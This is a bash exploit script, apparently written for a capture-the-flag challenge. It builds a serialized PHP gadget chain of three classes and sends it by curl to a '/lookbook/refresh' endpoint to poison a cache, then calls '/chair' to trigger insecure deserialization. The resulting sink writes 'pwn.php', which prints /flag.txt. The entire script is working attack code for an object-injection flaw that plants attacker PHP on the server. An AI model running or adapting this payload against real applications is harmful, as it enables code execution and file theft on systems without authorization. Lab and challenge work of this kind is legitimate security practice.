#!/usr/bin/env bash
set -euo pipefail

BASE="${1:-http://localhost:8080}"
JAR="$(mktemp)"

PAYLOAD="$(php -r '
class DeferredFrame { public bool $active = true; public mixed $buffer; }
class FrameQueue { public mixed $store; public array $items = [""]; }
class TemplateStore { public string $target = "pwn.php"; public string $prefix = "<?php echo file_get_contents(\"/flag.txt\"); ?>"; }
$f = new DeferredFrame();
$q = new FrameQueue();
$t = new TemplateStore();
$q->store = $t;
$f->buffer = $q;
echo base64_encode(serialize($f));
')"

echo "[*] Poisoning cache"
curl -sG "$BASE/lookbook/refresh" \
  -c "$JAR" -b "$JAR" \
  --data-urlencode 'view=interview' \
  --data-urlencode "snapshot=$PAYLOAD"
echo

echo "[*] Triggering sink"
curl -s "$BASE/chair?event=interview" \
  -c "$JAR" -b "$JAR"
echo